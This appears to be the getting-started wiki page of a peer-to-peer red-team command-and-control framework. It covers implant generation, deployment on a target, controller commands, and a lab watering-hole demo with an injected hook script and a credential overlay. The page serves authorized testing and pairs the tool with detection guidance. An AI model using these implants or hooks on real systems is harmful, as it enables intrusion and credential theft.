# Getting Started

This walkthrough takes you from a clean checkout to a working two-node mesh with an operator console. It mirrors the structure of Sliver's "Getting Started" but for Raccoon's Den's **serverless, peer-to-peer** model — there is no team server to stand up.

> **Authorized use only.** Raccoon's Den is a red-team framework. Run it only against systems you are authorized to test, inside an engagement scope. See [OpSec and Honesty Contract](OpSec-and-Honesty-Contract.md).

## 1. Build

```bash
make kitgen
make controller
```

This produces `kitgen` and `controller`. See [Installation and Build](Installation-and-Build.md) for garble/obfuscated builds and cross-compilation.

## 2. Create an operator key (required — fail-closed)

The shipped source has **no default signing key** and runs fail-closed. Generate your own:

```bash
kitgen keygen
# → prints an Ed25519 public key (bake into rascals) and a private key (keep secret)
```

Bake the **public** key into implants; keep the **private** key for signing in (`$APP_SYNC_KEY` / `sign`). Never put the private key on argv or in the repo.

## 3. Generate a rascal

```bash
export RD_OPERATOR_PUBKEY=<public-key-from-keygen>
kitgen generate --os linux --arch amd64 --key "$RD_OPERATOR_PUBKEY" --out rascal
```

This is a **stageless** implant (the default). For smaller initial-access footprints or fileless delivery, see [Deployment Modes](Deployment-Modes.md).

## 4. Start the mesh

Pick a shared mesh PSK and export it. **Never pass it on argv** — `-psk` defaults to
`$MESH_PSK`, so exporting the env var and omitting the flag keeps the secret out of the
process list and any command-line audit log:

```bash
export MESH_PSK='choose-a-strong-shared-key'
```

Start a first node (this is also the operator's local ingress):

```bash
./rascal -discovery both          # reads $MESH_PSK from the environment
```

Start a second rascal on the target and point it at the first via `-bootstrap` (or a [dead-drop](Discovery-and-Bootstrap.md) so no fixed address is baked in):

```bash
./rascal -discovery both -bootstrap /ip4/<node1-ip>/tcp/<port>/p2p/<peerID>
```

## 5. Drive it from the controller

In the same shell as your local rascal:

```bash
export APP_SYNC_KEY=<your-operator-private-key>
./controller            # add -graph for the web console
```

Then, in the REPL:

```
peers                   # see who's in the mesh
use <peerID>            # select a target
info                    # host/OS/user/pid/cwd
ps                      # processes (AV/EDR highlighted)
ls /                    # browse
back                    # deselect
```

Sign in with `sign -path <keyfile>` if you didn't set `$APP_SYNC_KEY`. Commands to peers are Ed25519-signed and verified fail-closed.

## 6. Recommended next moves

Before you point this at anything real, read the **[Recommendations & Deployment Playbook](Recommendations.md)** — it walks through key/PSK rotation, discovery/transport choices, mode selection, stealth combinations by network posture, and the detection pairing you owe the blue team. The short version:

- **Generate the operator key and pick a per-engagement PSK first** (steps 2 & 4 above are not optional — there is no default key and signing is fail-closed).
- **Prefer a dead-drop bootstrap** over a baked multiaddr so rotating infra doesn't mean rebuilding implants.
- **Match the mode to the access:** stageless when you control the foothold, staged for a size-constrained dropper. The Mode-3 shellcode stub is a documented **rest-gap** and is not buildable — don't plan around it.
- **Enable stealth deliberately, not maximally** — see the posture-based combinations in the playbook.

## 6b. Run the browser-hook / watering-hole demo

Two scripts, in this order:

```bash
./scripts/full-live-demo.sh start        # three operators, two meshes, three segments
./scripts/browser-hook-demo.sh           # the browser-hook scenario on top of it
```

The demo brings up **three operator consoles across two isolated meshes, a third network
segment, and every newer scenario in one run**:

| Stage | What it does | Switch off with |
|---|---|---|
| 👥 **Multi-operator** | **carol** joins mesh A as a co-operator — same PSK, her own key, her own console on a third port. Both consoles share `pkg/opchat`'s sealed chat and presence roster; every check is **cross-console** (alice posts, carol reads, and back), and **bob on mesh B must receive nothing** — different PSK, different pnet. Chat is **UI-only**; the terminal's view is `operator roster` / `operator info`. 7 checks | always on (it is the mesh layout) |
| 🗄 **SMB segment** | a third network, `fld-seg-smb`, with a **pinned `10.77.42.0/24`** — Docker's auto-assigned /16s are indistinguishable from the mesh networks. It holds a Samba fileserver that **neither console has an interface on**; one dual-homed pivot rascal is the only way in, which is what the SMB Browser's peer mode is for. The first check is the negative one (the console *cannot* dial 445), then browse through the pivot, then `route probe` naming the segment from the pivot's own routing table. 6 checks | `SMB=0` |
| 🧩 **In-memory BOFs** | the 64 BusyBOF tools, a BOF-to-BOF pipe chain, and the VNC server BOF's reverse connect on the cgo rascal — asserting **output**, never acceptance. 10 checks | `BOFS=0` |
| 🛡 **Evasion Profile Builder** | posts the card's own `/api/evasion/build`, follows the SSE stream, downloads the artifact and **runs it**: a rascal that joins the mesh and answers signed commands. Needs kitgen in the image (~100 MB). 9 checks | `KITGEN=0` |
| 📡 **Threat-intel feeds** | seeds the corpus in `fld-a-op` and refreshes it once — **~28 outbound HTTPS requests from your machine**, announced before it happens. The console then opens with real alerts rather than an empty card | `INTEL=0` |
| 🪝 **Browser hooks / watering hole** | invokes `scripts/browser-hook-demo.sh` (the same script, not a copy) — compromised news site, support desk, a real Chromium hooked through it, 16 checks | `HOOKS=0` |

Three operators, two meshes, three segments:

```
fld-mesh-a   172.23.0.0/16   alice + carol (co-operators, sealed chat + presence)
fld-mesh-b   172.24.0.0/16   bob           (different PSK → different pnet → invisible to A)
fld-seg-smb  10.77.42.0/24   the fileserver, behind one dual-homed pivot
```

Everything else in the demo is self-contained; the intel refresh is the **only** stage that
talks to the internet. `stop` now also removes the hook victim container, because a browser
left hooked after a teardown is exactly the kind of leftover this framework complains about
elsewhere.


The second one needs the first, because the hook listener lives **inside the console's
process** — the same process that serves the card's API. It then stands up, in one
container: the deliberately vulnerable **support desk** (`/queue`, `/agents`, `/settings`,
`/admin/vault` behind an HttpOnly cookie) and a **second site, the watering hole**
(`/news` — an industry-news page the desk's agents read, which is *not* the application they
log into). A headless Chromium signs in, then reads the news site, and the rest runs once
each: the **targeting gate** (a scanner-shaped visitor is served 0 bytes, the target gets the
payload), `capture`, `netprobe`, `swgen`, an **overlay credential typed through CDP**, and a
`mirror` of the session-gated vault.

**What it says about itself while running, and you should read it:**

| Simulated | Why it matters |
|---|---|
| **The compromise.** A `POST /implant` places the script tag on the news site. | A real watering hole needs an actual weakness in that third-party site — a vulnerable plugin, a stolen deploy key, a supply-chained include. Nothing in this repo finds that for you, and the POST is not the hard part. |
| **One origin for both sites.** The news page and the app are served by one process on one port. | **The biggest difference from reality.** It makes the watering hole same-origin with the application, so `mirror` succeeds. On a real third-party domain the Same-Origin Policy refuses that exact task — and the refusal is the finding. |
| **The victim's browser** runs with `--disable-background-timer-throttling`. | A real victim's background tab is throttled, so a real beacon goes slow rather than away. |

**Looking at the sites themselves.** Both lab sites are published on the host, so the watering
hole is something you open rather than something the script asserts:

| | |
|---|---|
| `http://127.0.0.1:8080/news` | the compromised industry-news article — this is where the implanted `<script src="http://fld-a-op:8099/….js">` sits |
| `http://127.0.0.1:8080/queue` | the target support desk. `/agents` and `/settings` answer **403** until a credential arrives, which is what the overlay module is for |

`SITE_BRIDGE` moves that port and `SITE_BRIDGE=0` keeps the sites container-internal.
**Loopback only, deliberately:** `hookvictim` is a vulnerable-by-design app, and that is its job
here — it has no business on the LAN. The scenario asserts both pages **from the host** after
deploying them, and checks the bodies rather than the status codes, because a 200 with an error
page would pass a status-only check.

**Watching the victim's side.** The demo publishes the hooked browser's DevTools endpoint on
`127.0.0.1:9333` (a socat hop, because Chromium binds its debug port to container-loopback and
ignores `--remote-debugging-address`). Point Chrome at `chrome://inspect` → *Configure* →
`127.0.0.1:9333` and you are looking at the page the hook runs in — including the credential
overlay while it is deployed. Loopback-only on the host: that endpoint is full control of that
browser.

**Both host ports step aside when something already owns them.** `CDP_BRIDGE` and `SITE_BRIDGE`
are starting points, not requirements: `full-live-demo.sh` bumps each to the next free port and
**prints the one it used**. That is not a convenience — a leftover container holding 9333 used to
take the entire scenario down with `Bind for 0.0.0.0:9333 failed: port is already allocated`, so
the sites were never deployed and the hook never ran, for a reason that had nothing to do with
the scenario.

`./scripts/browser-hook-demo.sh stop` removes the victim container; the listener keeps
running until `hook stop`.

## 7. Where to go next

- [Recommendations & Deployment Playbook](Recommendations.md) — best practices, "wie das am besten geht".
- [Command Reference](Command-Reference.md) — every operator/peer command.
- [Rascal Agent](Rascal-Agent.md) — every implant flag (transport, discovery, stealth, LoTS).
- [Architecture](Architecture.md) — how the serverless mesh actually works.
- [Deployment Modes](Deployment-Modes.md) — stageless vs staged vs shellcode.
- [Stealth Modules](Stealth-Modules.md) — gatekeeper, wire obfuscation, dead-drops, self-destruct.
- [Web UI](Web-UI.md) — the graph console, file browser, evasion builder.
- [Detection Engineering](Detection-Engineering.md) — the paired blue-team guidance.

> There is also a local Docker demo (`demos/live-mesh/docker-live-demo.sh`) that stands up an operator + peer mesh with the graph UI — a fast way to see the console without touching real targets.
